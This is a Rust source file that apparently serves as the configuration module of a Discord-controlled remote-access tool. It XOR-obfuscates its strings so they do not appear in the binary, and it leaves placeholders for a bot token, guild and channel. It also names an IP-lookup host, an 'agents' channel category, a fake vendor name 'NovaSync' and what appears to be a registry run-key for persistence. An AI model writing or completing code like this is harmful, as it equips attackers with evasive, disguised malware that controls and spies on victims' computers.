// Build-time obfuscated constants. The 16-byte XOR key is generated per build
// (BUILD_KEY=hex to pin it); plaintext never lands in .rdata.
include!(concat!(env!("OUT_DIR"), "/secrets.rs"));

const fn dec<const N: usize>(mut a: [u8; N]) -> [u8; N] {
    let mut i = 0;
    while i < N {
        a[i] ^= STR_KEY[i % STR_KEY.len()];
        i += 1;
    }
    a
}

fn s(v: &[u8]) -> String {
    let mut b = v.to_vec();
    for (i, x) in b.iter_mut().enumerate() {
        *x ^= STR_KEY[i % STR_KEY.len()];
    }
    String::from_utf8_lossy(&b).into_owned()
}

// ---- edit these ----
pub static TOKEN: &[u8] = &dec(*b"--token--");
pub static GUILD: &[u8] = &dec(*b"--guild_id--");
pub static CHANNEL: &[u8] = &dec(*b"--channel_id--");
// --------------------

pub static HOST: &[u8] = &dec(*b"discord.com");
pub static GATEWAY: &[u8] = &dec(*b"gateway.discord.gg");
pub static API: &[u8] = &dec(*b"/api/v10");
pub static UA: &[u8] = &dec(*b"DiscordBot (https://discord.com, 1.0)");
pub static IP_HOST: &[u8] = &dec(*b"checkip.amazonaws.com");
pub static CATEGORY: &[u8] = &dec(*b"agents");

pub static VENDOR: &[u8] = &dec(*b"NovaSync Labs");
pub static APP: &[u8] = &dec(*b"NovaSync");
pub static RUNKEY: &[u8] = &dec(*b"NovaSync");

pub fn token() -> String {
    s(TOKEN)
}
pub fn guild() -> String {
    s(GUILD)
}
pub fn channel() -> String {
    s(CHANNEL)
}
pub fn host() -> String {
    s(HOST)
}
pub fn gateway() -> String {
    s(GATEWAY)
}
pub fn api() -> String {
    s(API)
}
pub fn ua() -> String {
    s(UA)
}
pub fn ip_host() -> String {
    s(IP_HOST)
}
pub fn category() -> String {
    s(CATEGORY)
}
pub fn vendor() -> String {
    s(VENDOR)
}
pub fn app() -> String {
    s(APP)
}
pub fn runkey() -> String {
    s(RUNKEY)
}
